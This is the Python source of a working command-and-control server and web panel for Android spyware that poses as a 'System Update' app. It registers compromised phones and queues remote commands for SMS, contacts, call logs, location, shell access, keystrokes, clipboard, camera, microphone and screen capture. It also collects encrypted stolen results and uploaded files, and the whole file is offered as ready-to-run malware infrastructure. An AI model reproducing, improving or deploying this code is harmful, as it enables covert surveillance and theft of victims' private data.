#!/usr/bin/env python3
"""
System Update C2 server + web panel.

    pip install -r requirements.txt
    C2_TOKEN="same-secret-as-the-apk" uvicorn server:app --host 0.0.0.0 --port 8000

Panel: http://127.0.0.1:8000/admin
"""
import base64
import hashlib
import html
import json
import os
import sqlite3
import time
from contextlib import closing

from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from fastapi import Depends, FastAPI, File, Form, Header, HTTPException, UploadFile
from fastapi.responses import HTMLResponse, RedirectResponse

TOKEN = os.environ.get("C2_TOKEN", "change-me-shared-secret")
KEY = hashlib.sha256(TOKEN.encode()).digest()
DB = os.environ.get("C2_DB", "c2.db")
UPLOAD_DIR = os.environ.get("C2_UPLOADS", "uploads")
os.makedirs(UPLOAD_DIR, exist_ok=True)

app = FastAPI(title="System Update API")


def db():
    conn = sqlite3.connect(DB)
    conn.row_factory = sqlite3.Row
    return conn


def init():
    with closing(db()) as c:
        c.executescript(
            """
            CREATE TABLE IF NOT EXISTS devices (
                id TEXT PRIMARY KEY, info TEXT, last_seen INTEGER
            );
            CREATE TABLE IF NOT EXISTS commands (
                id INTEGER PRIMARY KEY AUTOINCREMENT, device TEXT, payload TEXT,
                delivered INTEGER DEFAULT 0, created INTEGER
            );
            CREATE TABLE IF NOT EXISTS results (
                id INTEGER PRIMARY KEY AUTOINCREMENT, device TEXT, type TEXT,
                data TEXT, ts INTEGER
            );
            """
        )
        c.commit()


init()


def auth(x_token: str = Header(default="")):
    if x_token != TOKEN:
        raise HTTPException(status_code=401, detail="bad token")


def decrypt(blob_b64: str) -> bytes:
    raw = base64.b64decode(blob_b64)
    return AESGCM(KEY).decrypt(raw[:12], raw[12:], None)


@app.get("/")
def root():
    return {"ok": True}


@app.post("/api/reg")
def reg(info: dict, _: None = Depends(auth)):
    device = str(info.get("id", "unknown"))
    with closing(db()) as c:
        c.execute(
            "INSERT INTO devices(id, info, last_seen) VALUES(?,?,?) "
            "ON CONFLICT(id) DO UPDATE SET info=excluded.info, last_seen=excluded.last_seen",
            (device, json.dumps(info), int(time.time())),
        )
        c.commit()
    return {"ok": True}


@app.get("/api/cmd/{device}")
def cmd(device: str, _: None = Depends(auth)):
    with closing(db()) as c:
        rows = c.execute(
            "SELECT id, payload FROM commands WHERE device=? AND delivered=0 ORDER BY id",
            (device,),
        ).fetchall()
        for r in rows:
            c.execute("UPDATE commands SET delivered=1 WHERE id=?", (r["id"],))
        c.execute("UPDATE devices SET last_seen=? WHERE id=?", (int(time.time()), device))
        c.commit()
    return [json.loads(r["payload"]) for r in rows]


@app.post("/api/result")
def result(body: dict, _: None = Depends(auth)):
    try:
        payload = json.loads(decrypt(body["blob"]))
    except Exception:
        raise HTTPException(status_code=400, detail="bad blob")
    with closing(db()) as c:
        c.execute(
            "INSERT INTO results(device, type, data, ts) VALUES(?,?,?,?)",
            (
                payload.get("device", "?"),
                payload.get("type", ""),
                json.dumps(payload.get("data")),
                payload.get("ts", int(time.time() * 1000)),
            ),
        )
        c.commit()
    return {"ok": True}


@app.post("/api/upload/{device}")
async def upload(
    device: str,
    path: str = Form(""),
    file: UploadFile = File(...),
    _: None = Depends(auth),
):
    dest = os.path.join(
        UPLOAD_DIR, "".join(ch if ch.isalnum() or ch in "._-" else "_" for ch in device)
    )
    os.makedirs(dest, exist_ok=True)
    name = os.path.basename(file.filename or "file")
    full = os.path.join(dest, f"{int(time.time())}_{name}")
    with open(full, "wb") as f:
        while chunk := await file.read(65536):
            f.write(chunk)
    with closing(db()) as c:
        c.execute(
            "INSERT INTO results(device, type, data, ts) VALUES(?,?,?,?)",
            (device, "file", json.dumps({"path": path, "saved": full}), int(time.time() * 1000)),
        )
        c.commit()
    return {"ok": True, "saved": full}


COMMANDS = [
    "ping", "info", "sms", "contacts", "calllog", "loc", "ls", "dl",
    "shell", "apps", "notif", "keys", "clip", "cam", "mic", "screen",
]


def fmt_ts(ms: int) -> str:
    return time.strftime("%Y-%m-%d %H:%M:%S", time.localtime((ms or 0) / 1000))


@app.get("/admin", response_class=HTMLResponse)
def admin():
    with closing(db()) as c:
        devices = c.execute("SELECT * FROM devices ORDER BY last_seen DESC").fetchall()
        results = c.execute("SELECT * FROM results ORDER BY id DESC LIMIT 150").fetchall()
        pending = c.execute(
            "SELECT * FROM commands WHERE delivered=0 ORDER BY id DESC LIMIT 50"
        ).fetchall()

    options = "".join(
        f'<option value="{html.escape(d["id"])}">'
        f'{html.escape(d["id"])} · {html.escape(str(d["info"]))[:48]}</option>'
        for d in devices
    )
    cmd_opts = "".join(f"<option>{c}</option>" for c in COMMANDS)
    dev_rows = "".join(
        f"<tr><td><code>{html.escape(d['id'])}</code></td>"
        f"<td class=dim>{html.escape(str(d['info']))}</td>"
        f"<td>{fmt_ts(d['last_seen'] * 1000)}</td></tr>"
        for d in devices
    )
    res_rows = "".join(
        f"<tr><td>{r['id']}</td><td><code>{html.escape(r['device'])}</code></td>"
        f"<td><b>{html.escape(r['type'])}</b></td>"
        f"<td><pre>{html.escape(str(r['data']))[:1000]}</pre></td>"
        f"<td class=dim>{fmt_ts(r['ts'])}</td></tr>"
        for r in results
    )
    pend_rows = "".join(
        f"<tr><td>{p['id']}</td><td><code>{html.escape(p['device'])}</code></td>"
        f"<td>{html.escape(p['payload'])}</td></tr>"
        for p in pending
    )

    return f"""<!doctype html>
<html><head><meta name="viewport" content="width=device-width,initial-scale=1">
<title>C2 panel</title>
<style>
body{{background:#0f1115;color:#d7dae0;font:14px/1.45 system-ui,sans-serif;margin:0;padding:24px}}
h1{{font-size:20px;margin:0 0 16px}}
h2{{font-size:15px;margin:28px 0 10px;color:#8ab4f8}}
table{{width:100%;border-collapse:collapse}}
td,th{{border-bottom:1px solid #23262d;padding:6px 8px;text-align:left;vertical-align:top}}
pre{{margin:0;white-space:pre-wrap;word-break:break-word;max-height:220px;overflow:auto;color:#b8bdc7}}
code{{color:#8ab4f8}}
.dim{{color:#6b7280}}
form{{display:flex;gap:8px;flex-wrap:wrap;margin:10px 0}}
input,select,button{{background:#171a21;color:#d7dae0;border:1px solid #2b2f38;border-radius:6px;padding:8px}}
button{{background:#1f6feb;border-color:#1f6feb;cursor:pointer}}
</style></head><body>
<h1>System Update · C2</h1>
<form method="post" action="/admin/cmd">
<select name="device">{options}</select>
<select name="name">{cmd_opts}</select>
<input name="args" value='{{}}' style="flex:1;min-width:220px">
<button>Kirim</button>
</form>
<h2>Device ({len(devices)})</h2>
<table><tr><th>ID</th><th>Info</th><th>Last seen</th></tr>{dev_rows}</table>
<h2>Result terbaru</h2>
<table><tr><th>#</th><th>Device</th><th>Type</th><th>Data</th><th>Waktu</th></tr>{res_rows}</table>
<h2>Command menunggu</h2>
<table><tr><th>#</th><th>Device</th><th>Payload</th></tr>{pend_rows}</table>
</body></html>"""


@app.post("/admin/cmd")
def admin_cmd(device: str = Form(...), name: str = Form(...), args: str = Form("{}")):
    try:
        parsed = json.loads(args or "{}")
    except json.JSONDecodeError:
        parsed = {}
    payload = {"name": name, "args": parsed}
    with closing(db()) as c:
        c.execute(
            "INSERT INTO commands(device, payload, created) VALUES(?,?,?)",
            (device, json.dumps(payload), int(time.time())),
        )
        c.commit()
    return RedirectResponse("/admin", status_code=303)
